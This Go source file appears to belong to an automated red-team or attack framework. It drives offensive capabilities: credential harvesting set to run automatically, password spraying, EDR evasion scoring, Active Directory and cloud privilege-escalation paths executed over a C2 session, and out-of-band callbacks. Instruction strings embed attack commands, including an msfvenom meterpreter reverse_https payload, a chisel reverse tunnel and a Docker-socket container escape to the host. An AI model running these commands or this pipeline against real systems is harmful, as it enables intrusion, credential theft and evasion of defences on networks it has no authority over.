			Capability: CapContainerExploit, Action: "detect_and_escape",
			Reason: "check if running in container and find escape vectors", Priority: 9,
		})
	}
	if te.caps.Registry.IsAvailable(CapCloudPrivesc) {
		suggestions = append(suggestions, SuggestedAction{
			Capability: CapCloudPrivesc, Action: "detect_and_enum",
			Reason: "detect cloud provider and enumerate for privesc", Priority: 8,
		})
	}
	if te.caps.Registry.IsAvailable(CapCredentialIntel) {
		suggestions = append(suggestions, SuggestedAction{
			Capability: CapCredentialIntel, Action: "harvest_and_correlate",
			Reason: "harvest credentials from initial access and correlate", Priority: 9,
			AutoExecute: true,
		})
	}

	return suggestions
}

// BeforeCredentialOp runs before any credential-related operation (spray,
// dump, kerberoast). It correlates existing credential data.
func (te *TaskEnhancer) BeforeCredentialOp(ctx TaskContext) *CapabilityResult {
	if !te.caps.Registry.IsAvailable(CapCredentialIntel) {
		return nil
	}
	r, err := te.caps.ExecuteCapability(CapCredentialIntel, ctx)
	if err != nil {
		te.caps.Logger.Warn("credential intel pre-check failed", "error", err)
		return nil
	}
	return r
}

// ForBlindTest generates OOB URLs for a blind vulnerability test.
func (te *TaskEnhancer) ForBlindTest(ctx TaskContext, vulnType string) (string, error) {
	if !te.caps.Registry.IsAvailable(CapOOB) || te.caps.OOB == nil {
		return "", fmt.Errorf("OOB capability is not available")
	}
	tag := fmt.Sprintf("%s:%s:%s", ctx.TaskID, ctx.TargetHost, vulnType)
	probe, err := te.caps.OOB.Allocate(ctx.TaskID, 0, tag)
	if err != nil {
		return "", fmt.Errorf("OOB allocate failed: %w", err)
	}
	return probe.CallbackURL, nil
}

// ForAPITarget suggests fuzzing via real tools (ffuf, nuclei, feroxbuster).
func (te *TaskEnhancer) ForAPITarget(ctx TaskContext) []SuggestedAction {
	if !te.caps.Registry.IsAvailable(CapAPIFuzzer) {
		return nil
	}
	var suggestions []SuggestedAction

	suggestions = append(suggestions, SuggestedAction{
		Capability: CapAPIFuzzer, Action: "discover_and_fuzz",
		Reason:   "use ffuf/nuclei/feroxbuster via Bash to discover and fuzz API endpoints",
		Priority: 7,
	})

	return suggestions
}

// --------------------------------------------------------------------------
// Capability execution methods (called by ExecuteCapability)
// --------------------------------------------------------------------------

func (oc *OffensiveCapabilities) execPayloadFactory(ctx TaskContext) *CapabilityResult {
	result := &CapabilityResult{Capability: CapPayloadFactory, Success: true, Data: make(map[string]interface{})}
	targetOS, _ := ctx.Params["target_os"].(string)
	arch, _ := ctx.Params["arch"].(string)
	format, _ := ctx.Params["format"].(string)
	result.Data["instruction"] = "Use msfvenom or the C2 payload generator via network_access (Bash). Example: msfvenom -p windows/x64/meterpreter/reverse_https LHOST=x LPORT=y -f exe -o payload.exe"
	result.Data["target_os"] = targetOS
	result.Data["arch"] = arch
	result.Data["format"] = format
	return result
}

func (oc *OffensiveCapabilities) execEDREvasion(ctx TaskContext) *CapabilityResult {
	result := &CapabilityResult{Capability: CapEDREvasion, Success: true, Data: make(map[string]interface{})}

	technique, _ := ctx.Params["technique"].(string)
	edrName, _ := ctx.Params["edr_name"].(string)

	if technique == "" {
		profile := oc.EDR.GetProfile(edrName)
		if profile != nil {
			techniques := oc.EDR.Recommend(*profile)
			result.Data["ranked_techniques"] = techniques
			for _, t := range techniques {
				result.Findings = append(result.Findings, Finding{
					Type: "evasion_ranked", Severity: "info",
					Title:   fmt.Sprintf("Technique %s scores %.0f against %s", t.Technique, t.Score*100, edrName),
					MitreID: t.MITRE,
				})
			}
		}
		return result
	}

	score := oc.EDR.Score(technique, edrName)
	result.Data["score"] = score
	result.Data["evasion_score"] = int(score.Score * 100)

	return result
}

func (oc *OffensiveCapabilities) execADPath(ctx TaskContext) *CapabilityResult {
	result := &CapabilityResult{Capability: CapADPath, Success: true, Data: make(map[string]interface{})}

	action, _ := ctx.Params["action"].(string)
	switch action {
	case "find_path":
		source, _ := ctx.Params["source"].(string)
		target, _ := ctx.Params["target"].(string)
		paths := oc.ADPath.ComputePaths(source, target)
		result.Data["paths"] = len(paths)
		for _, p := range paths {
			result.Findings = append(result.Findings, Finding{
				Type: "attack_path", Severity: "high",
				Title:       fmt.Sprintf("Path to %s: %d steps", target, len(p.Steps)),
				Description: formatPathSteps(p.Steps),
			})
		}
	case "find_da":
		daPath := oc.ADPath.ShortestToDA()
		if daPath != nil {
			result.Data["da_path_steps"] = len(daPath.Steps)
			result.Findings = append(result.Findings, Finding{
				Type: "da_path", Severity: "critical",
				Title:       fmt.Sprintf("Path to Domain Admin: %d steps", len(daPath.Steps)),
				Description: formatPathSteps(daPath.Steps),
			})
		}
	case "risk_report":
		report := oc.ADPath.ScoreRisk()
		result.Data["risk_report"] = report
	case "execute_path":
		// Drive a computed attack path on the target through a native C2 session.
		session, _ := ctx.Params["session"].(string)
		if oc.Native == nil || session == "" {
			result.Success = false
			result.Error = "native C2 session not configured"
			return result
		}
		source, _ := ctx.Params["source"].(string)
		target, _ := ctx.Params["target"].(string)
		c2, _ := ctx.Params["c2"].(string)
		paths := oc.ADPath.ComputePaths(source, target)
		if len(paths) == 0 {
			result.Success = false
			result.Error = "no attack path found"
			return result
		}
		exec := execx.Func(func(c context.Context, command string) (string, int, error) {
			return oc.Native(c, c2, session, command)
		})
		cfg := adpath.ExecutionConfig{
			Domain:   stringParam(ctx.Params, "domain"),
			Username: stringParam(ctx.Params, "username"),
			Hash:     stringParam(ctx.Params, "hash"),
			Password: stringParam(ctx.Params, "password"),
			Ticket:   stringParam(ctx.Params, "ticket"),
			Restrict: boolParam(ctx.Params, "restrict"),
		}
		execRes, err := oc.ADPath.Execute(context.Background(), &paths[0], cfg, exec)
		if err != nil {
			result.Success = false
			result.Error = err.Error()
			return result
		}
		result.Success = execRes.Success
		result.Data["execution"] = execRes
		for _, sr := range execRes.StepResults {
			sev := "info"
			if sr.Status == adpath.StepFailed {
				sev = "high"
			}
			result.Findings = append(result.Findings, Finding{
				Type: "ad_path_step", Severity: sev,
				Title:       fmt.Sprintf("AD step %s (%s): %s", sr.Step.Technique, sr.Status, sr.Step.Target.Name),
				Description: sr.Output,
				MitreID:     adpath.MitreID(sr.Step.Technique),
			})
		}
	default:
		nodes := oc.ADPath.GetNodes()
		edges := oc.ADPath.GetEdges()
		result.Data["nodes"] = len(nodes)
		result.Data["edges"] = len(edges)
	}

	return result
}

func (oc *OffensiveCapabilities) execCredentialIntel(ctx TaskContext) *CapabilityResult {
	result := &CapabilityResult{Capability: CapCredentialIntel, Success: true, Data: make(map[string]interface{})}

	action, _ := ctx.Params["action"].(string)
	switch action {
	case "correlate":
		corr := oc.CredInt.Correlate()
		result.Data["correlations"] = len(corr)
		for _, c := range corr {
			result.Findings = append(result.Findings, Finding{
				Type: "credential_match", Severity: "high",
				Title:       fmt.Sprintf("Credential match: %s across %s", c.Username, strings.Join(c.Services, ", ")),
				Description: fmt.Sprintf("Domain: %s, Confidence: %.0f%%", c.Domain, c.Confidence*100),
			})
		}
	case "smart_spray":
		sprayCfg := credint.SprayConfig{Targets: []string{ctx.TargetHost}}
		sprayResult, err := oc.CredInt.SmartSpray(sprayCfg)
		if err == nil {
			result.Data["spray_result"] = sprayResult
		} else {
			result.Error = err.Error()
		}
	default:
		stats := oc.CredInt.GetStats()
		result.Data["stats"] = stats
	}

	return result
}

func (oc *OffensiveCapabilities) execAPIFuzzer(ctx TaskContext) *CapabilityResult {
	result := &CapabilityResult{Capability: CapAPIFuzzer, Success: true, Data: make(map[string]interface{})}
	targetURL, _ := ctx.Params["target_url"].(string)
	if targetURL == "" {
		targetURL = ctx.TargetHost
	}
	result.Data["instruction"] = "Use ffuf, nuclei, or feroxbuster via network_access (Bash) for API fuzzing. Example: ffuf -u " + targetURL + "/FUZZ -w /usr/share/wordlists/dirb/common.txt"
	return result
}

func (oc *OffensiveCapabilities) execTrafficMod(ctx TaskContext) *CapabilityResult {
	result := &CapabilityResult{Capability: CapTrafficMod, Success: true, Data: make(map[string]interface{})}
	result.Data["instruction"] = "Use mitmproxy or Burp via network_access (Bash) for traffic interception. Example: mitmproxy -p 8080"
	return result
}

func (oc *OffensiveCapabilities) execAutoPivot(ctx TaskContext) *CapabilityResult {
	result := &CapabilityResult{Capability: CapAutoPivot, Success: true, Data: make(map[string]interface{})}
	result.Data["instruction"] = "Use chisel/ligolo-ng/ssh via network_access (Bash) for pivoting. Read the multi-pivot skill for strategy. Example: chisel server -p 8080 --reverse"
	return result
}

func (oc *OffensiveCapabilities) execLOLBins(ctx TaskContext) *CapabilityResult {
	result := &CapabilityResult{Capability: CapLOLBins, Success: true, Data: make(map[string]interface{})}

	objective, _ := ctx.Params["objective"].(string)
	if objective == "" {
		objective = "execute"
	}

	env := lolbins.EnvironmentInfo{OS: ctx.TargetOS}
	matches := oc.LOLBins.Match(env, lolbins.BinaryPurpose(objective))
	result.Data["matches"] = len(matches)

	for _, m := range matches {
		result.Findings = append(result.Findings, Finding{
			Type: "lolbin", Severity: "info",
			Title:       fmt.Sprintf("LOLBin: %s (detection: %s)", m.Binary.Name, m.Binary.Detection),
			Description: m.Binary.Description,
		})
	}

	return result
}

func (oc *OffensiveCapabilities) execContainerExploit(ctx TaskContext) *CapabilityResult {
	result := &CapabilityResult{Capability: CapContainerExploit, Success: true, Data: make(map[string]interface{})}
	result.Data["instruction"] = "Detect container: cat /proc/1/cgroup, ls /.dockerenv. Check caps: capsh --print. Read the container-escape skill for techniques. Docker socket escape: docker -H unix:///var/run/docker.sock run -v /:/host -it alpine chroot /host"

	return result
}

func (oc *OffensiveCapabilities) execCloudPrivesc(ctx TaskContext) *CapabilityResult {
	result := &CapabilityResult{Capability: CapCloudPrivesc, Success: true, Data: make(map[string]interface{})}

	provider, _ := ctx.Params["provider"].(string)
	if provider == "" {
		provider = "aws"
	}
	result.Data["provider"] = provider

	action, _ := ctx.Params["action"].(string)
	if action == "execute_chain" {
		session, _ := ctx.Params["session"].(string)
		if oc.Native == nil || session == "" {
			result.Success = false
			result.Error = "native C2 session not configured"
			return result
		}
		c2, _ := ctx.Params["c2"].(string)
		perms := parseStringList(ctx.Params["perms"])
		chains := oc.Cloud.FindPrivescPaths(cloudattack.CloudProvider(provider), perms)
		if len(chains) == 0 {
			result.Success = false
			result.Error = "no privilege escalation chain found for the supplied permissions"
			return result
		}
		exec := execx.Func(func(c context.Context, command string) (string, int, error) {
			return oc.Native(c, c2, session, command)
		})
		execRes, err := oc.Cloud.ExecuteChain(context.Background(), chains[0], exec)
		if err != nil {
			result.Success = false
			result.Error = err.Error()
			return result
		}
		result.Success = execRes.Success
		result.Data["execution"] = execRes
		for _, sr := range execRes.Steps {
			sev := "info"
			if sr.Status == "failed" {
				sev = "high"
			}
			result.Findings = append(result.Findings, Finding{
				Type: "cloud_privesc_step", Severity: sev,
				Title:       fmt.Sprintf("Cloud step %s: %s", sr.Step.Technique, sr.Status),
				Description: sr.Output,
			})
		}
		return result
	}

	chains := oc.Cloud.FindPrivescPaths(cloudattack.CloudProvider(provider), nil)
	result.Data["privesc_chains"] = len(chains)

	for _, c := range chains {
		result.Findings = append(result.Findings, Finding{
			Type: "cloud_privesc", Severity: "high",
			Title:       fmt.Sprintf("%s: %s → %s (%d steps)", c.Provider, c.StartAccess, c.TargetAccess, len(c.Steps)),
			Description: fmt.Sprintf("Detection risk: %s", c.DetectionRisk),
		})
	}

	return result
}

func (oc *OffensiveCapabilities) execOOB(ctx TaskContext) *CapabilityResult {
	result := &CapabilityResult{Capability: CapOOB, Success: true, Data: make(map[string]interface{})}

	if oc.OOB == nil {
		result.Success = false
		result.Error = "OOB server not initialized"
		return result
	}

	tag, _ := ctx.Params["tag"].(string)
	if tag == "" {
		tag = fmt.Sprintf("%s:%s", ctx.TaskID, ctx.TargetHost)
	}

	probe, err := oc.OOB.Allocate(ctx.TaskID, 0, tag)
	if err != nil {
		result.Success = false
		result.Error = err.Error()
		return result
	}
	result.Data["callback_url"] = probe.CallbackURL
	result.Data["tag"] = tag

	interactions := oc.OOB.Interactions(ctx.TaskID)
	result.Data["interactions"] = len(interactions)

	for _, ix := range interactions {
		result.Findings = append(result.Findings, Finding{
			Type: "oob_interaction", Severity: "high",
			Title:       fmt.Sprintf("OOB callback received: %s from %s", ix.CallbackMethod, ix.RemoteIP),
			Description: fmt.Sprintf("Label: %s, Path: %s", ix.ProbeLabel, ix.CallbackPath),
		})
	}

	return result
}

func (oc *OffensiveCapabilities) execBurpBridge(ctx TaskContext) *CapabilityResult {
	result := &CapabilityResult{Capability: CapBurpBridge, Success: true, Data: make(map[string]interface{})}

	if !oc.Burp.IsConnected() {
		result.Data["connected"] = false
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapBurpBridge, Action: "connect",
			Reason: "Burp Suite not connected; configure API URL and key", Priority: 5,
		})
		return result
	}

	result.Data["connected"] = true
	version, err := oc.Burp.GetVersion()
	if err == nil {
		result.Data["version"] = version
	}

	return result
}

// --------------------------------------------------------------------------
// Helpers
// --------------------------------------------------------------------------

func (oc *OffensiveCapabilities) scoreSuggestion(cap Capability, ctx TaskContext) *SuggestedAction {
	priority := 5

	if oc.Memory != nil {
		existing, _ := oc.Memory.Recall(MemoryQuery{
			EngagementID: ctx.EngagementID,
			Tags:         []string{string(cap.Name), ctx.TargetHost},
			Limit:        1,
		})
		if len(existing) > 0 && time.Since(existing[0].UpdatedAt) < 5*time.Minute {
			return nil
		}
	}

	for _, tag := range cap.Tags {
		for _, ctxTag := range ctx.Tags {
			if tag == ctxTag {
				priority += 2
			}
		}
	}

	if strings.Contains(ctx.TargetHost, "k8s") || strings.Contains(ctx.TargetHost, "container") {
		if cap.Name == CapContainerExploit {
			priority += 3
		}
	}
	if strings.Contains(ctx.TargetHost, "aws") || strings.Contains(ctx.TargetHost, "azure") || strings.Contains(ctx.TargetHost, "gcp") {
		if cap.Name == CapCloudPrivesc {
			priority += 3
		}
	}

	return &SuggestedAction{
		Capability: cap.Name,
		Action:     "auto",
		Reason:     cap.Description,
		Priority:   priority,
	}
}

func formatPathSteps(steps []adpath.PathStep) string {
	var parts []string
	for _, s := range steps {
		parts = append(parts, fmt.Sprintf("%s -[%s]-> %s", s.Source.Name, s.Technique, s.Target.Name))
	}
	return strings.Join(parts, " → ")
}

// stringParam reads a string parameter, returning "" when absent or untyped.
func stringParam(params map[string]interface{}, key string) string {
	v, _ := params[key].(string)
	return v
}

// boolParam reads a boolean parameter, returning false when absent or untyped.
func boolParam(params map[string]interface{}, key string) bool {
	v, _ := params[key].(bool)
	return v
}

// parseStringList accepts either a []string, or a comma-separated string, and
// returns the normalized list (used for cloud permission sets).
func parseStringList(v interface{}) []string {
	switch t := v.(type) {
	case []string:
		return t
	case []interface{}:
		out := make([]string, 0, len(t))
		for _, e := range t {
			if s, ok := e.(string); ok {
				out = append(out, s)
			}
		}
		return out
	case string:
		var out []string
		for _, p := range strings.Split(t, ",") {
			if s := strings.TrimSpace(p); s != "" {
				out = append(out, s)
			}
		}
		return out
	default:
		return nil
	}
}
